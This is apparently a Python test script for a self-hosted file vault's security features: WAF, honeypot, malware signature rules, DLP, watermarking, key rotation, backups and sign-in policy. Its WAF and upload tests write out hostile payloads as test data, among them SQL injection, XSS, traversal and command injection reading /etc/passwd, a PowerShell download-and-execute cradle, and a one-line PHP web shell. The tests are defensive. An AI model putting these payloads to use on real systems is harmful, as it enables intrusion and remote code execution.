import shutil, subprocess, hashlib
from datetime import datetime
from common import *
D=TMPD+'/tools'; shutil.rmtree(D, ignore_errors=True); os.makedirs(D)
shutil.copy(APP, D+'/app.py'); shutil.copytree(STATIC, D+'/static')
for f in ('requirements.txt','start.bat','trust-cert.bat','restore.bat'): shutil.copy(os.path.join(ROOT, f), D+'/'+f)
A = load(D+'/app.py', 'app_tools'); A.HIBP_CHECK = False
ok = lambda label, cond: print(('PASS ' if cond else 'FAIL ') + label)
sent = []
class FakeSMTP:
    def __init__(self, *a, **k): pass
    def __enter__(self): return self
    def __exit__(self, *a): return False
    def starttls(self, context=None): pass
    def login(self, u, p): pass
    def send_message(self, m): sent.append((m['To'], m['Subject'], m.get_content()))
A.smtplib.SMTP = FakeSMTP
c = A.app.test_client(); sec, _ = enroll(A, c, 'alice'); t = tok(c)
LAN = lambda ip: dict(environ_overrides={'REMOTE_ADDR': ip})
# ---------- WAF
w = A.app.test_client()
for label, url, data in [("SQLi in query", "/login?next=1' OR '1'='1", None), ("XSS in query", "/privacy?q=<script>alert(1)</script>", None),
                         ("traversal", "/static/../../etc/passwd", None), ("SQLi in form", "/login", {"username": "admin' --", "password": "x"}),
                         ("cmd injection", "/forgot", {"username": "a; cat /etc/passwd", "rkey": "x"}), ("SSTI", "/login?u={{7*7}}", None)]:
    r = w.post(B+url, data=data) if data else w.get(B+url)
    ok(f'WAF blocks {label}', r.status_code == 403 and 'Request blocked' in r.text)
ok('WAF does not inspect passwords', w.post(B+'/login', data={"username": "nobody", "password": "a' OR '1'='1 <script>"}).status_code == 302)
ok('normal pages pass the WAF', w.get(B+'/login').status_code == 200 and w.get(B+'/privacy').status_code == 200)
ok('WAF blocks logged as blocked', len(sql(A, "SELECT 1 FROM audit WHERE event LIKE 'waf_block:%' AND severity='blocked'")) == 6)
ok('repeated blocks raise the Probing alert', len(sql(A, "SELECT 1 FROM alerts WHERE rule='Probing'")) >= 1)
sql(A, "DELETE FROM ids_events"); sql(A, "DELETE FROM alerts")
# ---------- honeypot
r = A.app.test_client().get(B+'/wp-login.php', **LAN('192.168.1.90'))
ok('honeypot returns not found', r.status_code == 404)
ok('honeypot raises alert and bans the address', len(sql(A, "SELECT 1 FROM alerts WHERE rule='Honeypot page requested'")) == 1 and sql(A, "SELECT 1 FROM bans WHERE ip='192.168.1.90'"))
ok('banned address now blocked everywhere', A.app.test_client().get(B+'/login', **LAN('192.168.1.90')).status_code == 403)
# ---------- alert email
c.post(B+'/admin/mail', data=dict(csrf=t, action='save', host='smtp.gmail.com', port='587', user='vault.owner@example.com', password='abcdefghijklmnop'))
c.post(B+'/admin/policy', data=dict(csrf=t, action='alerts', alert_email='security@example.com'))
n = len(sent); A.app.test_client().get(B+'/.env', **LAN('192.168.1.91')); time.sleep(1.0)
ok('alert email sent for honeypot', len(sent) > n and sent[-1][0] == 'security@example.com' and 'ALERT' in sent[-1][1])
# ---------- signature rules
for name, data in [("tool.ps1.txt", b"powershell -nop -c \"(New-Object Net.WebClient).DownloadString('http://x/a')\""),
                   ("x.php.txt", b"<?php system($_GET['c']); ?>"), ("run.txt", b"Set s = CreateObject(\"WScript.Shell\")\ns.Run(\"calc\")")]:
    r = up(c, t, name, data); ok(f'signature rule blocks {name}', r.status_code == 422 and 'malware rule' in r.text)
ok('harmless text accepted', up(c, t, 'notes.txt', b'meeting notes about powershell training').status_code == 204)
# ---------- DLP
doc = b"Name: Test\nAadhaar: 2345 6789 0124\nPAN: ABCPE1234F\nCard 4111 1111 1111 1111\n"
import re as _re
def vh_fix(s):  # make a Verhoeff-valid Aadhaar
    base = '23456789012'
    for d in '0123456789':
        if A.verhoeff_ok(base + d): return base + d
aad = vh_fix(None); doc = doc.replace(b'2345 6789 0124', f"{aad[:4]} {aad[4:8]} {aad[8:]}".encode())
r = c.post(B+'/upload', data=dict(csrf=t, file=(io.BytesIO(doc), 'kyc.txt')), content_type='multipart/form-data', follow_redirects=True)
ok('DLP finds Aadhaar, PAN and card', all(x in r.text for x in ('Aadhaar number x1', 'PAN x1', 'Payment card number x1')))
ok('DLP label shown on dashboard', 'sensitive: Aadhaar' in c.get(B+'/dashboard').text)
ok('labels stored encrypted', b'Aadhaar' not in open(A.DB,'rb').read())
kfid = re.search(r'kyc\.txt.*?/download/(\w+)', c.get(B+'/dashboard').text, re.S).group(1)
r = c.post(B+'/share/'+kfid, data=dict(csrf=t, action='create', hours=1, max_dl=1, password=''), follow_redirects=True)
ok('sensitive file cannot be shared without a password', 'must have a password' in r.text)
ok('invalid Aadhaar ignored', A.dlp_scan('a.txt', b'1234 5678 9012') == [])
import zipfile as _z
zb = io.BytesIO()
with _z.ZipFile(zb, 'w') as z: z.writestr('word/document.xml', '<w:t>PAN ABCPE1234F</w:t>'); z.writestr('[Content_Types].xml', 'x')
ok('DLP reads Word files', 'PAN x1' in ' '.join(A.dlp_scan('a.docx', zb.getvalue())))
# ---------- watermark
from PIL import Image
ib = io.BytesIO(); Image.new('RGB', (400, 300), (200, 220, 240)).save(ib, 'PNG')
up(c, t, 'photo.png', ib.getvalue())
from reportlab.pdfgen import canvas as _cv
pb = io.BytesIO(); cv = _cv.Canvas(pb); cv.drawString(100, 700, 'Hello report'); cv.showPage(); cv.save()
up(c, t, 'report.pdf', pb.getvalue())
d = c.get(B+'/dashboard').text
pid = re.search(r'photo\.png.*?/download/(\w+)', d, re.S).group(1); fid_pdf = re.search(r'report\.pdf.*?/download/(\w+)', d, re.S).group(1)
ok('watermark link shown for PDF and PNG only', f'/download/{pid}/watermark' in d and f'/download/{fid_pdf}/watermark' in d and f'/download/{kfid}/watermark' not in d)
r = c.get(B+f'/download/{pid}/watermark'); im = Image.open(io.BytesIO(r.data))
ok('watermarked PNG differs from original and keeps size', r.status_code == 200 and im.size == (400, 300) and r.data != ib.getvalue() and 'watermarked' in r.headers['Content-Disposition'])
r = c.get(B+f'/download/{fid_pdf}/watermark')
from pypdf import PdfReader
txt = PdfReader(io.BytesIO(r.data)).pages[0].extract_text()
ok('watermarked PDF carries the username', r.status_code == 200 and 'alice' in txt and 'Hello report' in txt)
ok('original still downloads unchanged', c.get(B+f'/download/{pid}').data == ib.getvalue())
# ---------- key rotation
before = {f: open(os.path.join(A.BLOBS, f), 'rb').read() for f in os.listdir(A.BLOBS)}
up(c, t, 'notes.txt', b'version two of notes')
c.post(B+'/share/'+pid, data=dict(csrf=t, action='create', hours=1, max_dl=1, password=''))
other = A.app.test_client(); login(A, other, 'alice', sec)
r = c.post(B+'/security', data=dict(csrf=t, action='rotate_keys', password='wrong-password'), follow_redirects=True)
ok('rotation needs the right password', 'not correct' in r.text)
nfiles = sql(A, "SELECT COUNT(*) FROM files WHERE user_id=1")[0][0]
r = c.post(B+'/security', data=dict(csrf=t, action='rotate_keys', password=PW))
ok('rotation succeeds and shows a new recovery key', 'Encryption keys rotated' in r.text and 'Your recovery key' in r.text)
after = os.listdir(A.BLOBS)
ok('every file got a new blob, old ones removed', len(after) == nfiles and all('-r' in a for a in after) and not set(after) & set(before))
ok('files still download correctly', c.get(B+f'/download/{pid}').data == ib.getvalue())
ok('verify still passes (signature intact)', c.get(B+f'/verify/{fid_pdf}').text.count('&#9989;') == 3)
ok('version history still grouped', 'History (2)' in c.get(B+'/dashboard').text)
ok('other sessions signed out, shares removed', other.get(B+'/dashboard').headers.get('Location') == '/login' and not sql(A, "SELECT 1 FROM shares"))
sql(A, "DELETE FROM ratelimit"); sql(A, "DELETE FROM ids_events")
c2 = A.app.test_client(); login(A, c2, 'alice', sec); t = tok(c2); c = c2
ok('password still works after rotation', c.get(B+'/dashboard').status_code == 200)
ok('DLP labels survive rotation', 'sensitive: Aadhaar' in c.get(B+'/dashboard').text)
# ---------- scheduled backups
bdir = TMPD+'/tools_backups'; shutil.rmtree(bdir, ignore_errors=True); os.makedirs(bdir)
r = c.post(B+'/admin/policy', data=dict(csrf=t, action='backup', folder='relative/path', hours='24', keep='2', passphrase='backup-pass-123', confirm='backup-pass-123'), follow_redirects=True)
ok('relative folder refused', 'does not exist' in r.text)
r = c.post(B+'/admin/policy', data=dict(csrf=t, action='backup', folder=bdir, hours='24', keep='2', passphrase='backup-pass-123', confirm='backup-pass-123'), follow_redirects=True)
ok('scheduled backup runs on save', 'OK: securevault-' in r.text and len(os.listdir(bdir)) == 1)
for _ in range(2):
    time.sleep(1.1); c.post(B+'/admin/policy', data=dict(csrf=t, action='backup_now'))
ok('only the newest 2 kept', len(os.listdir(bdir)) == 2)
ok('backup passphrase not in clear', b'backup-pass-123' not in open(A.DB,'rb').read())
R=TMPD+'/tools_restore'; shutil.rmtree(R, ignore_errors=True); os.makedirs(R); shutil.copy(APP, R+'/app.py')
newest = sorted(os.listdir(bdir))[-1]
p = subprocess.run([sys.executable, '-I', R+'/app.py', '--restore', os.path.join(bdir, newest)], capture_output=True, text=True, env=dict(os.environ, SV_BACKUP_PASSPHRASE='backup-pass-123'))
ok('scheduled backup restores (rotated blob names included)', p.returncode == 0 and len(os.listdir(R+'/data/blobs')) == len(os.listdir(A.BLOBS)))
# ---------- code integrity
with A.app.test_request_context('/', base_url=B): ok('code baseline clean', A.code_changes() == [])
with open(D+'/static/upload.js', 'a') as f: f.write('\n// tampered\n')
with A.app.test_request_context('/', base_url=B): ch = A.code_integrity_check()
ok('tampered file detected and alerted', ch == ['static/upload.js'] and sql(A, "SELECT 1 FROM alerts WHERE rule='Program files changed'"))
ok('policy page shows CHANGED', 'CHANGED' in c.get(B+'/admin/policy').text)
c.post(B+'/admin/policy', data=dict(csrf=t, action='accept_code'))
with A.app.test_request_context('/', base_url=B): ok('accepting makes it trusted', A.code_changes() == [])
sql(A, "UPDATE settings SET value='{}' WHERE key='code_baseline'")
with A.app.test_request_context('/', base_url=B): ok('editing the trusted list itself is detected', A.code_changes() == ['(the trusted list itself was altered)'])
c.post(B+'/admin/policy', data=dict(csrf=t, action='accept_code'))
# ---------- sign-in policy
sql(A, "DELETE FROM ratelimit"); sql(A, "DELETE FROM ids_events")
b = A.app.test_client(); bsec, _ = enroll(A, b, 'bobby')
c.post(B+'/admin/policy', data=dict(csrf=t, action='signin', hours='03:00-03:01', max_sessions='1'))
sql(A, "DELETE FROM ratelimit"); sql(A, "DELETE FROM ids_events")
nowm = datetime.now().hour * 60 + datetime.now().minute
r = A.app.test_client().post(B+'/login', data=dict(username='bobby', password=PW), follow_redirects=True)
ok('user refused outside sign-in hours' if not (180 <= nowm < 181) else 'hours (skipped: test ran at 03:00)', 'only allowed between' in r.text or 180 <= nowm < 181)
ok('admin is never locked out by hours', (login(A, A.app.test_client(), 'alice', sec), True)[1])
c.post(B+'/admin/policy', data=dict(csrf=tok(A.app.test_client()) if False else t, action='signin', hours='', max_sessions='1')) if False else None
sql(A, "UPDATE settings SET value='' WHERE key='login_hours'"); sql(A, "DELETE FROM ratelimit"); sql(A, "DELETE FROM ids_events")
b1 = A.app.test_client(); login(A, b1, 'bobby', bsec)
b2 = A.app.test_client(); login(A, b2, 'bobby', bsec, headers={'User-Agent': 'Other'})
ok('device limit 1: the older session is signed out', b1.get(B+'/dashboard').headers.get('Location') == '/login' and b2.get(B+'/dashboard').status_code == 200)
sql(A, "UPDATE settings SET value='' WHERE key='max_sessions'")
# ---------- proof of work
sql(A, "DELETE FROM ratelimit"); sql(A, "DELETE FROM ids_events")
pw_c = A.app.test_client()
for i in range(3): pw_c.post(B+'/login', data=dict(username='bobby', password='Wrong!pass-%d' % i))
pg = pw_c.get(B+'/login').text
ok('puzzle appears after 3 failures', 'data-pow' in pg and 'pow.js' in pg)
r = pw_c.post(B+'/login', data=dict(username='bobby', password=PW), follow_redirects=True)
ok('sign-in without solving is refused', 'short check' in r.text)
ch = re.search(r'name=pow_ch value="([^"]+)"', pw_c.get(B+'/login').text).group(1)
sol = next(i for i in range(10**7) if int.from_bytes(hashlib.sha256(f"{ch}:{i}".encode()).digest()[:4], 'big') >> (32 - A.POW_BITS) == 0)
r = pw_c.post(B+'/login', data=dict(username='bobby', password=PW, pow_ch=ch, pow_sol=str(sol)))
ok('solved puzzle lets the right password in', r.headers.get('Location') == '/mfa')
r = A.app.test_client().post(B+'/login', data=dict(username='bobby', password=PW, pow_ch=ch, pow_sol=str(sol)), follow_redirects=True)
ok('a solved puzzle works only once', 'short check' in r.text)
# ---------- score, dashboard, reports
sql(A, "DELETE FROM ratelimit"); sql(A, "DELETE FROM ids_events")
c3 = A.app.test_client(); login(A, c3, 'alice', sec)
p = c3.get(B+'/security').text
ok('security score shown', 'Account security score' in p and '/100' in p)
p = c3.get(B+'/admin/dashboard').text
ok('dashboard renders charts and tables', p.count('<svg') == 2 and 'Firewall blocks by rule' in p and 'sqli' in p and 'Honeypot pages requested' in p)
for path, needle in [('/reports/threats', 'Elevation of privilege'), ('/reports/risks', 'Residual risk heat map'),
                     ('/reports/compliance', 'Rule 8(3)'), ('/reports/scans', 'security-scan.bat')]:
    r = c3.get(B+path); ok(f'report page {path}', r.status_code == 200 and needle in r.text)
ok('reports need sign-in', A.app.test_client().get(B+'/reports/risks').headers.get('Location') == '/login')
ok('policy page admin-only', b2.get(B+'/admin/policy').status_code == 403 and b2.get(B+'/admin/dashboard').status_code == 403)
ok('log retention is one year', A.LOG_RETENTION_DAYS == 365)
